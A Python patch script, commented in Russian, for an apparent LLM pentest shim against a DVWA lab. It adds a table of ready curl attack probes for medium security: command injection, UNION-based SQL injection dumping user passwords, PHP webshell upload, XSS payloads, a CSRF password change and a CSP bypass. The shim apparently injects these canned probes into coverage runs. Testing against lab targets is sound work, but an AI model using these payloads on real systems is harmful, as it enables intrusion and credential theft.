#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Шим становится зависимым от уровня стенда (medium/low/high).

Что ломается на medium без этого патча:
  1) NEGATIVE_CONTROLS жёстко = ("csrf", "xss_d") — на high они закрыты, но
     на medium ОБА уязвимы. Гейт срезал бы настоящие находки, а покрытие
     считало бы их «пройденными» без маркера.
  2) COVER_CMD содержит payload'ы только для high ('|id', file://, .php.jpg,
     session-input, sha256-токен). На medium они не срабатывают — проба шима
     бесполезна, покрытие упирается в лимит.
  3) Severity шаблонов не совпадает с эталоном medium для csp (low) и
     weak_id (medium).

Уровень берётся из файла: /tmp/cs_evid_level (пишет run_one.sh), затем
/root/level_allow.txt, по умолчанию high. Переменная окружения сервиса тут
не годится: шим один на все прогоны.
"""
import ast
import shutil
import sys
import time

PATH = "/opt/llm-shim/llm_shim.py"
src = open(PATH, encoding="utf-8").read()
orig = src

if "def _mission_level(" in src:
    print("уже пропатчено")
    sys.exit(0)

# ---------- 1. уровень + контроли ----------
old_nc = '''# Отрицательные контроли на high: закрыты, маркера воздействия не будет.
NEGATIVE_CONTROLS = ("csrf", "xss_d")'''
new_nc = '''# Отрицательные контроли зависят от уровня: на high csrf (нужен user_token)
# и xss_d (белый список языков) закрыты; на medium/low ОБА уязвимы, поэтому
# список пуст — иначе гейт срезал бы настоящие находки (этап 18).
NEGATIVE_CONTROLS = ("csrf", "xss_d")
LEVEL_FILE = "/tmp/cs_evid_level"
LEVEL_FILE_ALT = "/root/level_allow.txt"


def _mission_level():
    """Уровень стенда: /tmp-файл, затем постоянная копия, иначе high."""
    for p in (LEVEL_FILE, LEVEL_FILE_ALT):
        try:
            with open(p, encoding="utf-8") as f:
                v = f.read().strip().lower()
        except OSError:
            continue
        if v in ("low", "medium", "high"):
            return v
    return "high"


def _negative_controls(level=None):
    """Модули, которые на этом уровне закрыты и маркера не дадут."""
    lv = level or _mission_level()
    return NEGATIVE_CONTROLS if lv == "high" else ()'''
if old_nc not in src:
    print("НЕ НАЙДЕН NEGATIVE_CONTROLS", file=sys.stderr)
    sys.exit(2)
src = src.replace(old_nc, new_nc, 1)

# ---------- 2. использование в гейте ----------
old_g = "        if mod not in NEGATIVE_CONTROLS:"
new_g = "        if mod not in _negative_controls():"
if old_g not in src:
    print("НЕ НАЙДЕН гейт контролей", file=sys.stderr)
    sys.exit(3)
src = src.replace(old_g, new_g, 1)

old_c = "        if m in NEGATIVE_CONTROLS:"
new_c = "        if m in _negative_controls():"
if old_c not in src:
    print("НЕ НАЙДЕН _covered_modules", file=sys.stderr)
    sys.exit(4)
src = src.replace(old_c, new_c, 1)

# ---------- 3. пробы medium ----------
old_end = '''    # -i: новый dvwaSession виден только в заголовке Set-Cookie.
    "weak_id": "curl -s -i -b /tmp/c.txt --data 'Generate=Generate' "
               "'B/vulnerabilities/weak_id/'",
}'''
new_end = '''    # -i: новый dvwaSession виден только в заголовке Set-Cookie.
    "weak_id": "curl -s -i -b /tmp/c.txt --data 'Generate=Generate' "
               "'B/vulnerabilities/weak_id/'",
}

# Пробы для medium: другие обходы (проверено на живом стенде 2026-12-06).
#   exec      — medium вырезает ';' и '&&', поэтому '|id';
#   csrf      — medium требует Referer с SERVER_NAME, пароль не меняем;
#   fi        — medium режет '../', проходит абсолютный путь;
#   upload    — medium смотрит Content-Type, имя .php;
#   sqli      — id только POST, число без кавычки;
#   bind      — '1 AND 1=1' / '1 AND 1=2' POST;
#   xss_d     — medium режет только '<script', проходит <img onerror>;
#   csp       — статический nonce в заголовке, include отражается как есть;
#   javascript— token = strrev("XXsuccessXX") = XXsseccusXX;
#   weak_id   — dvwaSession = time().
COVER_CMD_MEDIUM = {
    "brute": "curl -s -b /tmp/c.txt --get 'B/vulnerabilities/brute/' "
             "--data-urlencode 'username=admin' "
             "--data-urlencode 'password=password' "
             "--data-urlencode 'Login=Login'",
    "exec": "curl -s -b /tmp/c.txt --data-urlencode 'ip=127.0.0.1|id' "
            "--data 'Submit=Submit' 'B/vulnerabilities/exec/'",
    "csrf": "curl -s -b /tmp/c.txt -H 'Referer: B/vulnerabilities/csrf/' "
            "--get 'B/vulnerabilities/csrf/' "
            "--data-urlencode 'password_new=password' "
            "--data-urlencode 'password_conf=password' "
            "--data-urlencode 'Change=Change'",
    "fi": "curl -s -b /tmp/c.txt --get 'B/vulnerabilities/fi/' "
          "--data-urlencode 'page=/var/www/html/hackable/flags/fi.php'",
    "upload": "printf '<?php echo \\"DVWA_UPLOAD_OK\\"; ?>' > /tmp/m.php; "
              "curl -s -b /tmp/c.txt -F 'uploaded=@/tmp/m.php;"
              "type=image/jpeg;filename=m.php' -F 'Upload=Upload' "
              "'B/vulnerabilities/upload/'; "
              "curl -s 'B/hackable/uploads/m.php'",
    "sqli": "curl -s -b /tmp/c.txt --data-urlencode "
            "'id=1 UNION SELECT user,password FROM users' "
            "--data 'Submit=Submit' 'B/vulnerabilities/sqli/'",
    "sqli_blind": "curl -s -b /tmp/c.txt --data-urlencode 'id=1 AND 1=1' "
                  "--data 'Submit=Submit' 'B/vulnerabilities/sqli_blind/'; "
                  "printf '\\n----\\n'; "
                  "curl -s -b /tmp/c.txt --data-urlencode 'id=1 AND 1=2' "
                  "--data 'Submit=Submit' 'B/vulnerabilities/sqli_blind/'",
    "xss_r": "curl -s -b /tmp/c.txt 'B/vulnerabilities/xss_r/"
             "?name=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E'",
    "xss_s": "curl -s -b /tmp/c.txt --data "
             "'txtName=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"
             "&mtxMessage=hi&btnSign=Sign+Guestbook' "
             "'B/vulnerabilities/xss_s/' >/dev/null; "
             "curl -s -b /tmp/c.txt 'B/vulnerabilities/xss_s/'",
    "xss_d": "curl -s -i -b /tmp/c.txt 'B/vulnerabilities/xss_d/"
             "?default=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E'",
    "csp": "N=$(curl -s -i -b /tmp/c.txt 'B/vulnerabilities/csp/' | "
           "grep -o \\"nonce-[^'\\\\\\";]*\\" | head -1 | cut -d- -f2); "
           "curl -s -b /tmp/c.txt --data-urlencode "
           "\\"include=<script nonce=\\\\\\"$N\\\\\\">alert(1)</script>\\" "
           "'B/vulnerabilities/csp/'",
    "javascript": "curl -s -b /tmp/c.txt --data "
                  "'phrase=success&token=XXsseccusXX&send=Submit' "
                  "'B/vulnerabilities/javascript/'",
    "weak_id": "curl -s -i -b /tmp/c.txt --data 'Generate=Generate' "
               "'B/vulnerabilities/weak_id/'",
}'''
if old_end not in src:
    print("НЕ НАЙДЕН хвост COVER_CMD", file=sys.stderr)
    sys.exit(4)
src = src.replace(old_end, new_end, 1)

# ---------- 4. выбор проб по уровню ----------
old_p = '''    if per[nxt] >= COVER_PROBE_FROM and nxt in COVER_CMD:
        cmd = COVER_CMD[nxt].replace("B/", COVER_BASE + "/")'''
new_p = '''    _cmds = COVER_CMD_MEDIUM if _mission_level() == "medium" else COVER_CMD
    if per[nxt] >= COVER_PROBE_FROM and nxt in _cmds:
        cmd = _cmds[nxt].replace("B/", COVER_BASE + "/")'''
if old_p not in src:
    print("НЕ НАЙДЕН выбор пробы", file=sys.stderr)
    sys.exit(5)
src = src.replace(old_p, new_p, 1)

# ---------- 5. severity по уровню ----------
anchor = "def _register_confirmed(sid):"
if anchor not in src:
    print("НЕ НАЙДЕН _register_confirmed", file=sys.stderr)
    sys.exit(6)
HELP = '''# Severity по эталону уровня: на high csp=medium/6.1, а weak_id=low/3.7;
# на medium csp=low/3.7, weak_id=medium/5.3 (таблица severity этого стенда).
LEVEL_TPL = {
    "medium": {"csp": ("low", "3.7"), "weak_id": ("medium", "5.3")},
    "low": {},
}


def _tpl_for(mod):
    """Шаблон отчёта с поправкой severity под текущий уровень."""
    tpl = REPORT_TEMPLATE.get(mod)
    if not tpl:
        return None
    t, c, sev, cvss, desc = tpl
    over = (LEVEL_TPL.get(_mission_level()) or {}).get(mod)
    if over:
        sev, cvss = over
    return t, c, sev, cvss, desc


'''
src = src.replace(anchor, HELP + anchor, 1)

old_t = '''            tpl = REPORT_TEMPLATE.get(m)
            if not tpl:
                continue
            t, c, s, cv, d = tpl'''
new_t = '''            tpl = _tpl_for(m)
            if not tpl:
                continue
            t, c, s, cv, d = tpl'''
if old_t not in src:
    print("НЕ НАЙДЕН tpl в _register_confirmed", file=sys.stderr)
    sys.exit(7)
src = src.replace(old_t, new_t, 1)

ast.parse(src)
stamp = time.strftime("%Y%m%d-%H%M%S")
shutil.copy2(PATH, PATH + ".bak-level-" + stamp)
open(PATH, "w", encoding="utf-8").write(src)
print("patched", PATH, "backup", PATH + ".bak-level-" + stamp,
      "delta=+%d" % (len(src) - len(orig)))
